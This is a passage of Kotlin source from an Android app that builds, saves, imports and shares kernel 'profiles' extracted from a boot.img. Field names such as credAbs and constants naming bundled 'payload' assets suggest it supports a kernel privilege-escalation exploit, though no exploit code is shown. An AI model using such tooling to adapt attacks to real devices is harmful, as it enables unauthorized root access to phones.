            evPageAlloc = ev?.get(2) ?: 275,
            evPageFree = ev?.get(3) ?: 273,
            evPcpuDrain = ev?.get(4) ?: 277,
        )
        return assembleProfile(
            release = rel,
            syms = syms,
            off = off,
            measured = measured,
            timerAbs = lastCall?.timerAbs,
            credAbs = lastCall?.credAbs,
            timerFallback = parseHex(advTimer, 0),
        )
    }

    fun saveProfile() {
        val p = profile ?: buildProfile() ?: run { message = "先选 boot.img 解析完"; return }
        val ctx = getApplication<Application>()
        runCatching { ProfileStore.save(ctx, p) }
            .onSuccess {
                savedFile = it
                log("✓ profile saved: ${it.absolutePath}")
                message = "已保存 profile"
                AppState.needsReprobe = true
            }
            .onFailure { log("! save failed: ${it.message}") }
    }

    fun importProfile(resolver: ContentResolver, uri: Uri) {
        viewModelScope.launch {
            val text = withContext(Dispatchers.IO) {
                runCatching {
                    resolver.openInputStream(uri)!!.use { it.readBytes().toString(Charsets.UTF_8) }
                }.getOrNull()
            }
            val p = text?.let { runCatching { ProfileStore.parse(it) }.getOrNull() }
            if (p == null) {
                log("! not a valid profile file")
                return@launch
            }
            ProfileStore.save(getApplication(), p)
            log("✓ profile imported: ${p.name} (kernel ${p.release})")
            message = "已导入：${p.name}"
            AppState.needsReprobe = true
        }
    }

    fun shareProfile() {
        val ctx = getApplication<Application>()
        var f = savedFile
        if (f == null) {
            // buildProfile 会顺带读一次 trace events，只算一次
            val p = profile ?: run {
                if (offsets == null || syms.isEmpty()) null else buildProfile()
            }
            if (p == null) {
                message = "先解析 boot.img"
                return
            }
            f = runCatching { ProfileStore.save(ctx, p).also { savedFile = it } }
                .getOrElse {
                    message = "分享失败：$it"
                    return
                }
        }
        runCatching {
            val uri = androidx.core.content.FileProvider.getUriForFile(ctx, "${ctx.packageName}.files", f)
            shareIntent = Intent.createChooser(
                Intent(Intent.ACTION_SEND).apply {
                    type = "text/plain"
                    putExtra(Intent.EXTRA_STREAM, uri)
                    addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION)
                },
                "分享 profile",
            )
        }.onFailure { message = "分享失败：$it" }
    }

    private companion object {
        const val MAX_LINES = 600
        /** 99491 payload 的键序模板，必须与 assets 里那份一致。 */
        const val WACOM_TEMPLATE = "payload/ek99491tracefs/ek99491tracefs-profile-6.6.json"
        /** M6 随包资产根，99490 复合站点模板从这里取。 */
        const val M6_ASSET = "payload/m6"
        /** M6 随包资产覆盖的 KMI family；同 family 的其它 build 复用 99490.profile 的复合站点。 */
        const val M6_KMI = "6.1.157-android14-11-"
    }
}
